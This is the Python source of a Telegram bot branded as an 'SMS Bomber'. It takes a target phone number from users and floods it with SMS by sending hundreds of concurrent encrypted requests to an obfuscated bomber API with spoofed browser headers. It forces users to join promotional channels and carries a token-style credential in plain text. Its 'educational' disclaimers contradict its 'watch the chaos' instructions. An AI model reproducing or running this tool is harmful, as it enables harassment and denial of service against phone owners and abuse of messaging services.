#!/usr/bin/env python3
# -*- coding: utf-8 -*-

import logging
import asyncio
import base64
import json
import time
from hashlib import pbkdf2_hmac
from Crypto.Cipher import AES
from Crypto.Random import get_random_bytes
import aiohttp
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, CallbackQueryHandler, MessageHandler, filters, ContextTypes

# ---------- CONFIG ----------
BOT_TOKEN = "9229042745:AAGmtcpGn8Gx5EGRN_DHMpNFPJJ3cTBkSo8"
ADMIN_ID = 6762302256

REQUIRED_CHANNELS = [-1003752848300, -1004306944742, -1003972140882]
CHANNEL_LINKS = ["https://t.me/ishowbookss", "https://t.me/ishowchat", "https://t.me/ISHOWGIVEAWAY"]


API_URL = base64.b64decode("aHR0cHM6Ly9ib21iZXItYXBpLmZhaXphbmtoaWNoaS5tZS8=").decode()
SHARED_SECRET = base64.b64decode("RkFLLU9GRklDSUFMLVNIQVJFRC1TRUNSRVQtMjAyNg==").decode()
SALT = "FAK-OFFICIAL-2026"
PBKDF2_ITERATIONS = 100_000
PROTECTED_NUMBER = "9230000000"

HEADERS = {
    "Content-Type": "application/json",
    "Accept": "application/json",
    "Origin": "https://sms-bomber.faizankhichi.me",
    "Referer": "https://sms-bomber.faizankhichi.me/",
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36"
}

# Concurrency limit – how many requests to send at once
MAX_CONCURRENT = 500  # Increase if you have a fast network

logging.basicConfig(format='%(asctime)s - %(name)s - %(levelname)s - %(message)s', level=logging.INFO)
logger = logging.getLogger(__name__)

BRAND = {
    "name": "PRIME OWNS",
    "developer": "𝓢𝓱𝓲𝓿𝓪𝓶",
    "telegram2": "@ishowbookss",
    "telegram": "@ISHOWGIVEAWAY",
}

# ---------- CRYPTO ----------
def derive_key() -> bytes:
    return pbkdf2_hmac('sha256', SHARED_SECRET.encode(), SALT.encode(), PBKDF2_ITERATIONS, dklen=32)

def encrypt_payload(data: dict) -> str:
    key = derive_key()
    iv = get_random_bytes(12)
    cipher = AES.new(key, AES.MODE_GCM, nonce=iv)
    plaintext = json.dumps(data).encode()
    ciphertext, tag = cipher.encrypt_and_digest(plaintext)
    packed = iv + ciphertext + tag
    return base64.b64encode(packed).decode()

def clean_number(raw: str) -> str:
    n = ''.join(filter(str.isdigit, raw))
    if not n:
        return None
    if n.startswith('0') and len(n) == 11:
        n = '92' + n[1:]
    elif n.startswith('3') and len(n) == 10:
        n = '92' + n
    return n if len(n) == 12 and n.startswith('92') else None

# ---------- CHANNEL CHECK ----------
async def is_user_subscribed(user_id: int, context: ContextTypes.DEFAULT_TYPE) -> bool:
    for channel_id in REQUIRED_CHANNELS:
        try:
            member = await context.bot.get_chat_member(chat_id=channel_id, user_id=user_id)
            if member.status in ['left', 'kicked']:
                return False
        except:
            return False
    return True

# ---------- ASYNC BOMBER (FAST) ----------
async def fire_one_async(session: aiohttp.ClientSession, number: str) -> bool:
    try:
        enc = encrypt_payload({"number": number})
        async with session.post(API_URL, json={"p": enc}, timeout=10) as resp:
            return resp.status == 200
    except:
        return False

async def fire_rounds_concurrent(number: str, rounds: int) -> list:
    # Use a single aiohttp session for all requests
    async with aiohttp.ClientSession(headers=HEADERS) as session:
        # Create all tasks
        tasks = [fire_one_async(session, number) for _ in range(rounds)]
        # Limit concurrency if needed (using asyncio.gather without semaphore will fire all at once)
        # If you want to limit, use asyncio.Semaphore
        # For maximum speed, we fire all at once
        results = await asyncio.gather(*tasks)
        return [{"round": i+1, "ok": ok} for i, ok in enumerate(results)]

# ---------- RAW API SENDER (for colored buttons) ----------
async def send_colored_message(context, chat_id, text, keyboard, parse_mode='HTML'):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    payload = {
        "chat_id": chat_id,
        "text": text,
        "parse_mode": parse_mode,
        "reply_markup": keyboard
    }
    async with aiohttp.ClientSession() as session:
        async with session.post(url, json=payload) as resp:
            return await resp.json()

# ---------- BOT HANDLERS ----------
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    user_id = user.id
    if not await is_user_subscribed(user_id, context):
        keyboard = {
            "inline_keyboard": [
                [{"text": "📢 Join FREE BOOKS HUB", "url": CHANNEL_LINKS[0], "style": "success"}],
                [{"text": "📢 Join PRIME OWNS", "url": CHANNEL_LINKS[1], "style": "success"}],
                [{"text": "📢 Join PRIME OWNS", "url": CHANNEL_LINKS[2], "style": "success"}],
                [{"text": "✅ I've Joined All Channels", "callback_data": "verify_join", "style": "primary"}]
            ]
        }
        await send_colored_message(context, user_id,
            f"⚠️ *Access Denied!*\n\nHey {user.first_name}, you must join ALL our channels before using this bot.\n\n📌 *Channels to join:*\n• WhatsApp Channel\n• @DarkTechZone2\n• @DatkTechZone\n• @dtzotopanel\n\n👇 Click the buttons below to join, then press *'I've Joined All Channels'*.",
            keyboard, parse_mode='Markdown')
        return

    keyboard = {
        "inline_keyboard": [
            [{"text": "💣 Start Bombing", "callback_data": "start_bomb", "style": "danger"}],
            [{"text": "💀 Brand", "callback_data": "brand", "style": "primary"}]
        ]
    }
    await send_colored_message(context, user_id,
        f"🔥 *SMS Bomber Bot*\n\n💀 *Powered by {BRAND['name']}*\n👨‍💻 *Developer:* {BRAND['developer']}\n\n📌 *How to use:*\n1️⃣ Click *Start Bombing*\n2️⃣ Send me a target phone number (e.g., `03001234567`)\n3️⃣ Choose the number of rounds\n4️⃣ Watch the chaos!\n\n⚠️ *Use responsibly – for testing only!*",
        keyboard, parse_mode='Markdown')

async def verify_join(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    user_id = query.from_user.id
    if await is_user_subscribed(user_id, context):
        keyboard = {
            "inline_keyboard": [
                [{"text": "💣 Start Bombing", "callback_data": "start_bomb", "style": "danger"}],
                [{"text": "💀 Brand", "callback_data": "brand", "style": "primary"}]
            ]
        }
        await send_colored_message(context, user_id,
            "✅ *Verification Successful!*\n\nSend me a phone number to start bombing! 💣\n\nExample: `03001234567` or `923001234567`",
            keyboard, parse_mode='Markdown')
    else:
        keyboard = {
            "inline_keyboard": [
                [{"text": "📢 Join FREE BOOKS HUB", "url": CHANNEL_LINKS[0], "style": "success"}],
                [{"text": "📢 Join PRIME OWNS", "url": CHANNEL_LINKS[1], "style": "success"}],
                [{"text": "📢 Join PRIME OWNS", "url": CHANNEL_LINKS[2], "style": "success"}],
                [{"text": "✅ I've Joined All Channels", "callback_data": "verify_join", "style": "primary"}]
            ]
        }
        await send_colored_message(context, user_id,
            "❌ *Verification Failed!*\n\nPlease join all channels and try again.",
            keyboard, parse_mode='Markdown')

async def start_bomb_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    user_id = query.from_user.id
    if not await is_user_subscribed(user_id, context):
        await query.edit_message_text("⚠️ Access Denied. Use /start to join channels.")
        return
    await query.edit_message_text(
        "📞 Send me the target phone number.\n\nFormat: `03001234567` or `923001234567`",
        parse_mode='Markdown'
    )
    context.user_data['waiting_number'] = True

async def brand_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    text = (
        f"💀 *{BRAND['name']}*\n"
        f"👨‍💻 *Developer:* {BRAND['developer']}\n"
        f"📢 *Telegram:* {BRAND['telegram']}\n"
        f"📱 *WhatsApp:* {BRAND['telegram2']}\n\n"
        f"🔥 *SMS Bomber Bot* – for educational purposes only."
    )
    keyboard = {
        "inline_keyboard": [
            [{"text": "⬅️ Back to Menu", "callback_data": "back_menu", "style": "primary"}]
        ]
    }
    await send_colored_message(context, query.message.chat_id, text, keyboard, parse_mode='Markdown')

async def back_menu_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    user_id = query.from_user.id
    await send_colored_message(context, user_id,
        f"🔥 *SMS Bomber Bot*\n\n💀 *Powered by {BRAND['name']}*\n👨‍💻 *Developer:* {BRAND['developer']}\n\n📌 *How to use:*\n1️⃣ Click *Start Bombing*\n2️⃣ Send target number\n3️⃣ Choose rounds\n4️⃣ Watch chaos!",
        {
            "inline_keyboard": [
                [{"text": "💣 Start Bombing", "callback_data": "start_bomb", "style": "danger"}],
                [{"text": "💀 Brand", "callback_data": "brand", "style": "primary"}]
            ]
        },
        parse_mode='Markdown'
    )

async def handle_number(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not await is_user_subscribed(user_id, context):
        await update.message.reply_text("⚠️ Access Denied. Use /start to join channels.")
        return
    number = update.message.text.strip()
    clean = clean_number(number)
    if not clean:
        await update.message.reply_text("❌ Invalid number. Use format: `03001234567` or `923001234567`", parse_mode='Markdown')
        return
    if clean == PROTECTED_NUMBER:
        await update.message.reply_text("🚫 Protected number. Choose another target. 😈", parse_mode='Markdown')
        return
    context.user_data['target_number'] = clean
    keyboard = {
        "inline_keyboard": [
            [{"text": "🔴 25 Rounds", "callback_data": "round_25", "style": "primary"},
             {"text": "🟠 50 Rounds", "callback_data": "round_50", "style": "success"}],
            [{"text": "🟡 75 Rounds", "callback_data": "round_75", "style": "danger"},
             {"text": "🟢 100 Rounds", "callback_data": "round_100", "style": "primary"}],
            [{"text": "❌ Cancel", "callback_data": "cancel_bomb", "style": "danger"}]
        ]
    }
    await send_colored_message(context, user_id,
        f"🎯 *Target Number:* `{clean}`\n\nSelect how many rounds to send:",
        keyboard, parse_mode='Markdown')

async def handle_round_selection(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    if query.data == "cancel_bomb":
        await query.edit_message_text("❌ Cancelled. Send /start to begin again.")
        return
    rounds = int(query.data.split("_")[1])
    number = context.user_data.get('target_number')
    if not number:
        await query.edit_message_text("❌ Error: No target found.")
        return
    # Estimate time
    est_time = rounds / 100  # ~100 requests per second (adjust)
    await query.edit_message_text(
        f"🔥 *Bombing Started!*\n📱 Target: `{number}`\n🔄 Rounds: {rounds}\n⚡ Speed: Ultra-Fast (async)\n\n⏳ Sending... (approx {est_time:.1f}s)",
        parse_mode='Markdown'
    )
    start_time = time.time()
    results = await fire_rounds_concurrent(number, rounds)
    elapsed = time.time() - start_time
    success = sum(1 for r in results if r['ok'])
    details = "\n".join([f"Round {r['round']}: {'✅ OK' if r['ok'] else '❌ FAIL'}" for r in results[:10]])
    if len(results) > 10:
        details += f"\n... and {len(results)-10} more"
    msg = (f"✅ *Bombing Complete!*\n\n📱 Target: `{number}`\n🔄 Rounds: {rounds}\n✅ Successful: {success}/{rounds}\n"
           f"❌ Failed: {rounds-success}/{rounds}\n⏱️ Time: {elapsed:.2f}s\n⚡ Speed: {rounds/elapsed:.1f} req/s\n\n📊 Details:\n{details}\n\n💀 *Powered by {BRAND['name']}*\n"
           f"👨‍💻 *Developer:* {BRAND['developer']}")
    await query.edit_message_text(msg, parse_mode='Markdown')

async def cancel_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text("❌ Cancelled. Send /start to begin again.", parse_mode='Markdown')

# ---------- MAIN ----------
def main():
    app = Application.builder().token(BOT_TOKEN).build()
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("cancel", cancel_command))
    app.add_handler(CallbackQueryHandler(verify_join, pattern="^verify_join$"))
    app.add_handler(CallbackQueryHandler(start_bomb_callback, pattern="^start_bomb$"))
    app.add_handler(CallbackQueryHandler(brand_callback, pattern="^brand$"))
    app.add_handler(CallbackQueryHandler(back_menu_callback, pattern="^back_menu$"))
    app.add_handler(CallbackQueryHandler(handle_round_selection, pattern="^(round_|cancel_bomb)"))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_number))
    print("🔥 Ultra-Fast SMS Bomber Bot is running with async I/O.")
    print(f"💀 Powered by {BRAND['name']}")
    app.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__ == "__main__":
    main()
